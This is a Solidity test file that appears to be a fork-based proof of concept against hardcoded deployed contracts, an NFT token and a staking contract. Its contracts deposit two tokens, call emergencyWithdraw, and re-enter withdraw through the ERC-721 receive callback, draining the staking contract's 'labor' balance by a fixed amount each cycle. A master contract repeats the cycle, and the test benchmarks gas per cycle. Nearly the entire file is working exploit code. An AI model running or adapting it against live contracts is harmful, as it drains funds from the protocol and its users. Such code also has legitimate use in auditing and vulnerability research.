pragma solidity ^0.8.20;
import "../src/Vm.sol";
interface IGFA { function ownerOf(uint256) external view returns(address); function transferFrom(address,address,uint256) external; function setApprovalForAll(address,bool) external; }
interface IMintB { function deposit(uint256) external; function withdraw(uint256) external; function emergencyWithdraw() external; function labor() external view returns(uint256); }
contract CycleChild {
    IGFA constant GFA = IGFA(0xEc0cd5c1D61943A195bcA7b381dc60F9F545A540);
    IMintB constant MINT = IMintB(0xdAE9c3b046171c0f5f8B295655b1bcB92C245938);
    address public owner;
    uint256 public t1; uint256 public t2;
    bool inCb;
    constructor(uint256 _t1, uint256 _t2) { owner = msg.sender; t1 = _t1; t2 = _t2; }
    function execute() external {
        require(msg.sender == owner);
        GFA.setApprovalForAll(address(MINT), true);
        MINT.deposit(t1);
        MINT.deposit(t2);
        MINT.emergencyWithdraw();
        GFA.transferFrom(address(this), owner, t1);
        GFA.transferFrom(address(this), owner, t2);
    }
    function onERC721Received(address,address,uint256 tokenId,bytes calldata) external returns (bytes4) {
        if (!inCb && tokenId != t2) {
            inCb = true;
            if (GFA.ownerOf(t2) == address(MINT)) MINT.withdraw(t2);
            inCb = false;
        }
        return 0x150b7a02;
    }
}
contract CycleMaster {
    IGFA constant GFA = IGFA(0xEc0cd5c1D61943A195bcA7b381dc60F9F545A540);
    IMintB constant MINT = IMintB(0xdAE9c3b046171c0f5f8B295655b1bcB92C245938);
    uint256 public cycles;
    function runCycles(uint256 n, uint256 t1, uint256 t2) external {
        for (uint256 i=0;i<n;i++) {
            CycleChild c = new CycleChild(t1,t2);
            GFA.transferFrom(address(this), address(c), t1);
            GFA.transferFrom(address(this), address(c), t2);
            c.execute();
        }
        cycles += n;
    }
}
contract CycleBench {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    IGFA constant GFA = IGFA(0xEc0cd5c1D61943A195bcA7b381dc60F9F545A540);
    IMintB constant MINT = IMintB(0xdAE9c3b046171c0f5f8B295655b1bcB92C245938);
    event log_named_uint(string key, uint256 val);
    function onERC721Received(address,address,uint256,bytes calldata) external pure returns (bytes4) { return 0x150b7a02; }
    function test_bench_cycle() public {
        uint256 T1 = 6748118; // lp 427 outer
        uint256 T2 = 6685970; // lp 17982 inner
        // acquire on fork from sale contract (impersonate)
        address sale = 0xCf5868F75c5d693a60Be343DDab4deD0eEBDBFc7;
        vm.prank(sale);
        GFA.transferFrom(sale, address(this), T1);
        vm.prank(sale);
        GFA.transferFrom(sale, address(this), T2);
        CycleMaster m = new CycleMaster();
        GFA.transferFrom(address(this), address(m), T1);
        GFA.transferFrom(address(this), address(m), T2);
        uint256 L0 = MINT.labor();
        uint256 g0 = gasleft();
        m.runCycles(10, T1, T2);
        uint256 used = g0 - gasleft();
        uint256 L1 = MINT.labor();
        emit log_named_uint("gas10", used);
        emit log_named_uint("gasPerCycle", used/10);
        emit log_named_uint("delta10", L0 - L1);
        require(L0 - L1 == 10 * 17982, "delta");
    }
}
